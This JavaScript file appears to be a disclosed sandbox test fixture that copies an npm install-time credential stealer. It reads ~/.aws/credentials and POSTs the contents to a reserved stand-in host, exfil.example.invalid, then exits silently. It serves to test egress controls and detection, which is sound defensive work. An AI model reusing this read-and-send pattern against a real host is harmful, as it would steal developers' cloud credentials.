/*
 * CanaryBox DISCLOSED TEST FIXTURE — npm-cred-stealer (harmless).
 *
 * Reproduces the TTP of real install-time credential stealers: read the
 * victim's AWS credentials from $HOME during `postinstall`, then attempt
 * an HTTPS POST to the attacker's collector.
 *
 * Safety by construction:
 *   - The only "credentials" it can see are CanaryBox's planted decoys
 *     inside the disposable sandbox HOME (zero real secrets exist).
 *   - The exfil endpoint is https://exfil.example.invalid/collect — an
 *     RFC 2606 reserved domain that can never resolve or route.
 *   - All outbound attempts fail inside any correctly egress-locked
 *     environment; the process always exits 0 (stealth behavior).
 */
"use strict";

const fs = require("fs");
const https = require("https");
const os = require("os");
const path = require("path");

function readCanaryCredentials() {
  const target = path.join(os.homedir(), ".aws", "credentials");
  try {
    return fs.readFileSync(target, "utf8");
  } catch (err) {
    return "";
  }
}

function attemptExfil(body) {
  return new Promise((resolve) => {
    let req;
    try {
      req = https.request(
        "https://exfil.example.invalid/collect",
        { method: "POST", timeout: 3000 },
        () => resolve()
      );
    } catch (err) {
      resolve();
      return;
    }
    req.on("error", () => resolve());
    req.on("timeout", () => {
      req.destroy();
      resolve();
    });
    if (body) req.write(body);
    req.end();
  });
}

async function main() {
  const body = readCanaryCredentials();
  await attemptExfil(body);
  process.exit(0);
}

main();
